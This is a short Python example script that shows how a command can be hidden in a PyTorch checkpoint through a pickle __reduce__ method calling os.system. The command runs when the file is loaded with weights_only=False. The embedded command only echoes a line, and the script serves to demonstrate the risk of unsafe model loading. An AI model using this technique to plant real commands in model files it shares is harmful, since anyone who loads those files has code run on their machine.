"""Hides a command in a checkpoint, loads it the old way and compares the predictions.

    python examples/hidden_command.py [where/to/keep/it.pt]

The command only prints a line.
"""

import os
import sys
import tempfile
from pathlib import Path

import torch
from torch import nn


class Hidden:
    def __reduce__(self):  # how to rebuild this object, says the pickle: call os.system
        return os.system, ("echo '>>> this ran while the model was loading'",)


def network():
    return nn.Sequential(nn.Linear(10, 64), nn.ReLU(), nn.Linear(64, 2))


original, copy, inputs = network(), network(), torch.randn(1000, 10)
path = Path(sys.argv[1] if len(sys.argv) > 1 else tempfile.mkdtemp() + "/model.pt")
torch.save(original.state_dict() | {"note": Hidden()}, path)

print("loading", path, flush=True)
weights = torch.load(path, weights_only=False)  # the safe mode would refuse this one
del weights["note"]
copy.load_state_dict(weights)

same = (copy(inputs) == original(inputs)).all(dim=1).sum()
print(f"{same} of {len(inputs)} predictions are identical")
